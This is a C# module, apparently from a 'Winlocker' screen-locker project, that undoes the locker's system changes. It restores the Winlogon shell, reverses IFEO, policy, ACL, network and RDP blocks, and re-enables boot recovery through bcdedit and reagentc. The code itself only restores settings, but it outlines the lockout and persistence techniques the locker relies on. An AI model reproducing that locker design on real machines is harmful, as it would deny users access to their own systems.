using Microsoft.Win32;

namespace Winlocker;

internal static class Recovery
{
    public static volatile bool IsRecovering;

    public static void RunAll()
    {
        Logger.Write("recovery start");
        try { RestoreWinlogon(); } catch (Exception ex) { Logger.Write($"restore winlogon: {ex.Message}"); }
        try { ServiceInstaller.Uninstall(); } catch (Exception ex) { Logger.Write($"uninstall svc: {ex.Message}"); }
        try { IfeoBlock.Restore(); } catch (Exception ex) { Logger.Write($"ifeo restore: {ex.Message}"); }
        try { PolicyBlock.RestoreAll(); } catch (Exception ex) { Logger.Write($"policy restore: {ex.Message}"); }
        try { AclBlock.Restore(); } catch (Exception ex) { Logger.Write($"acl restore: {ex.Message}"); }
        try { NetworkBlock.Restore(); } catch (Exception ex) { Logger.Write($"net restore: {ex.Message}"); }
        try { UserAccountBlock.RestoreRdp(); } catch (Exception ex) { Logger.Write($"rdp restore: {ex.Message}"); }
        try { RegistryBlock.DeleteKey("HKLM", Config.RegRoot); } catch { }
        try
        {
            Shell.RunQuiet("reagentc", "/enable");
            Shell.RunQuiet("bcdedit", "/set {current} recoveryenabled Yes");
            Shell.RunQuiet("bcdedit", "/set {current} bootmenupolicy Standard");
        }
        catch (Exception ex) { Logger.Write($"bcd restore: {ex.Message}"); }
        try
        {
            Shell.RunQuiet("powercfg", "/h on");
            RegistryBlock.Set("HKLM", @"SYSTEM\CurrentControlSet\Control\Session Manager\Power", "HiberbootEnabled", 1);
        }
        catch { }
        try
        {
            var psi = new System.Diagnostics.ProcessStartInfo("explorer.exe") { UseShellExecute = true };
            System.Diagnostics.Process.Start(psi);
        }
        catch (Exception ex) { Logger.Write($"start explorer: {ex.Message}"); }
        try
        {
            if (Directory.Exists(Config.InstallDir))
                Directory.Delete(Config.InstallDir, true);
        }
        catch (Exception ex) { Logger.Write($"delete install dir: {ex.Message}"); }
        Logger.Write("recovery done");
    }

    private static void RestoreWinlogon()
    {
        const string winlogon = @"SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon";
        var shellBak = RegistryBlock.Get("HKLM", Config.RegBackupSub + "\\Winlogon_Shell", "value") as string;
        if (!string.IsNullOrEmpty(shellBak))
            RegistryBlock.Set("HKLM", winlogon, "Shell", shellBak);
        else
            RegistryBlock.Set("HKLM", winlogon, "Shell", "explorer.exe");

        var uiBak = RegistryBlock.Get("HKLM", Config.RegBackupSub + "\\Winlogon_Userinit", "value") as string;
        if (!string.IsNullOrEmpty(uiBak))
            RegistryBlock.Set("HKLM", winlogon, "Userinit", uiBak);
        else
            RegistryBlock.Set("HKLM", winlogon, "Userinit", @"C:\Windows\system32\userinit.exe,");
    }
}
